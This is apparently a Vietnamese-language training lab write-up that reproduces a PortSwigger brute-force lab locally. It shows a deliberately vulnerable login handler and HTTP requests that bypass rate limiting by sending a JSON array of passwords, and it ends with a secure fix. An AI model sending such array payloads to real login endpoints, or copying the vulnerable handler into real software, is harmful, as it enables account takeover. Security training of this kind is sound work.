# Broken brute-force protection, multiple credentials per request

## 1. Origin and objective

Lab local này mô phỏng [PortSwigger lab: Broken brute-force protection, multiple credentials per request](https://portswigger.net/web-security/authentication/password-based/lab-broken-brute-force-protection-multiple-credentials). Endpoint mong đợi password là một chuỗi nhưng lại chấp nhận mảng và thử mọi phần tử trong cùng một HTTP request. Mục tiêu là đăng nhập tài khoản Carlos.

Credential seed local là `carlos:michael`. Không cần Email client hoặc Exploit server.

## 2. Build and access the lab

Chạy trong thư mục lab có file `docker-compose.yml`:

```powershell
docker compose up --build -d
```

Mở [http://localhost:3214](http://localhost:3214). Dừng lab trong cùng thư mục:

```powershell
docker compose down
```

Source vulnerable: [app/auth_labs.py](app/auth_labs.py). Tham khảo an toàn: [../secure-reference/lab-01.py](../secure-reference/lab-01.py).

## 3. Source code analysis and root cause

Đoạn code dưới đây trích từ `multiple_login()` thật của lab local. Chú thích tiếng Việt ngay trên từng dòng đánh dấu luồng từ JSON do client kiểm soát đến nhánh xử lý mảng và rate limiter:

```python
data = await request.json()  # Source: JSON body do client kiểm soát.
username = str(data.get("username", ""))
password = data.get("password")  # Chưa xác thực password chỉ là một chuỗi.
user = USERS.get(username)

if isinstance(password, list):  # Mảng được xử lý trước limiter.
    valid = any(
        str(candidate) == user["password"]
        for candidate in password
    )
    if valid:
        session = token("session")  # Candidate đúng tạo session xác thực.
        SESSIONS[session] = username
        response = web.HTTPFound("/my-account")
        response.set_cookie("session", session, httponly=True, samesite="Lax")
        return response
    return json_response({"error": "Invalid username or password"}, 401)

now = time.time()  # Limiter chỉ được áp dụng sau nhánh mảng.
attempts = [stamp for stamp in FAILED.get(username, []) if now - stamp < 10]
if len(attempts) >= 5:
    return json_response({"error": "Too many requests"}, 429)
FAILED[username] = attempts + [now]  # Chỉ lần thử dạng scalar được đếm.
```

Root cause là lệch giữa input contract và cơ chế accounting: đăng nhập chấp nhận batch password nhưng chống brute-force lại đếm HTTP request, không đếm từng lần kiểm tra credential.

## 4. Reproduce the lab step by step

### Step 1 — Capture the baseline login request

Gửi login sai một lần để lấy request trong Burp. Endpoint local là `POST /login`, `Content-Type: application/json`:

```http
POST /login HTTP/1.1
Host: localhost:3214
Content-Type: application/json

{"username":"carlos","password":"wrong-password"}
```

Response bình thường là HTTP 401. Bước này xác nhận baseline và định dạng body.

### Step 2 — Confirm the scalar-password rate limit

Để test lặp lại ổn định, có thể gọi tiện ích local `POST /reset` trước; endpoint này chỉ phục vụ simulator, không thuộc workflow PortSwigger gốc. Gửi năm lần sai với password dạng chuỗi trong vòng 10 giây: mỗi lần trả HTTP 401. Lần sai thứ sáu trả HTTP 429 `Too many requests`.

### Step 3 — Check how the endpoint handles password types

Gửi một candidate sai nhưng đặt trong array:

```http
POST /login HTTP/1.1
Host: localhost:3214
Content-Type: application/json

{"username":"carlos","password":["wrong-password"]}
```

Response vẫn là HTTP 401 vì candidate sai. Tuy nhiên request không tăng bộ đếm `FAILED` và không bị HTTP 429 dù scalar limiter đã đạt ngưỡng. Đây là bằng chứng nhánh list chạy trước limiter.

### Step 4 — Submit multiple passwords in one request

Gửi nhiều giá trị trong array, bao gồm password seed local `michael`:

```http
POST /login HTTP/1.1
Host: localhost:3214
Content-Type: application/json

{"username":"carlos","password":["wrong-one","123456","password","michael","qwerty"]}
```

`any()` lần lượt so sánh candidate với password lưu. Khi gặp `michael`, handler tạo session và redirect; toàn bộ danh sách vẫn chỉ được tính là một HTTP request.

### Step 5 — Verify the authenticated session

Response thành công là HTTP 302 tới `/my-account` và có cookie `session`. Gửi request account kèm cookie đó; trang phải hiển thị Carlos cùng trạng thái solved.

## 5. Secure fix

Từ chối password không phải scalar trước khi xác thực và áp dụng rate limit cho từng lần thử:

```python
if not isinstance(password, str):
    return False, "Invalid username or password"

# Áp dụng rate limit theo tài khoản và nguồn trước khi kiểm tra giá trị này.
valid = hmac.compare_digest(password, user["password"])
if not valid:
    return False, "Invalid username or password"
```

Không ép kiểu object/mảng thành chuỗi. Nếu hệ thống cần batch API thực sự, phải giới hạn số phần tử và tính từng candidate vào quota. Rate-limit state nên lưu phía server, gắn với account và ngữ cảnh nguồn, không phụ thuộc cookie do client kiểm soát. Mẫu an toàn đầy đủ nằm ở [../secure-reference/lab-01.py](../secure-reference/lab-01.py).

## 6. Conclusion

Bypass xảy ra vì array branch thử nhiều password trước khi limiter cấp request chạy. Schema chặt chỉ nhận một password và accounting theo từng credential attempt sẽ đóng lỗ hổng.
